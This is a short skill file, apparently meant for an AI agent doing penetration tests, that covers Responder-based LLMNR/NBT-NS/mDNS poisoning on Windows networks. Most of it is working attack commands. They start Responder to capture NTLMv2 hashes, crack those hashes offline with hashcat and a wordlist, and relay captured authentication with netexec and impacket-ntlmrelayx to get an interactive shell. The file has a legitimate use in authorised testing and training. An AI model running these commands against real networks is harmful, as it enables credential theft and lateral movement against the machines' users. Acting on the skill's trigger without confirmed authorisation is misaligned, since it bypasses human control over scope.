---
name: responder
description: "Invoke this skill when pentesting an internal Windows network. Responder poisons LLMNR/NBT-NS/mDNS to capture NTLMv2 hashes from Windows machines, then crack offline with hashcat."
---

# responder: LLMNR/NBT-NS poisoning

**Requires:** direct access to same network segment as targets (use ligolo-ng tunnel first if pivoting).

## Basic usage

```bash
# Identify your interface inside the target network
ip a

# Start Responder (poison all protocols)
responder -I <interface> -wrf

# Or via Python directly
python3 /opt/responder/Responder.py -I <interface> -wrf
```

## Key flags

| Flag | Description |
|------|-------------|
| `-I eth0` | Interface to listen on |
| `-w` | Enable WPAD rogue proxy |
| `-r` | Enable answers for netbios wredir |
| `-f` | Enable fingerprinting |
| `-v` | Verbose output |
| `--lm` | Force LM hashing (legacy) |

## Captured hashes location

```bash
# Hashes saved to:
cat /opt/responder/logs/SMB-NTLMv2-*.txt

# Crack with hashcat
hashcat -m 5600 /opt/responder/logs/SMB-NTLMv2-*.txt \
  /usr/share/wordlists/rockyou.txt --force
```

## Workflow: Responder → relay → shell

```bash
# If SMB signing disabled (check with netexec):
netexec smb <subnet>/24 --gen-relay-list /tmp/no-signing.txt

# Run ntlmrelayx instead (impacket) to relay, not just capture
python3 /opt/responder/Responder.py -I eth0 -wrf --lm &
impacket-ntlmrelayx -tf /tmp/no-signing.txt -smb2support -i
```
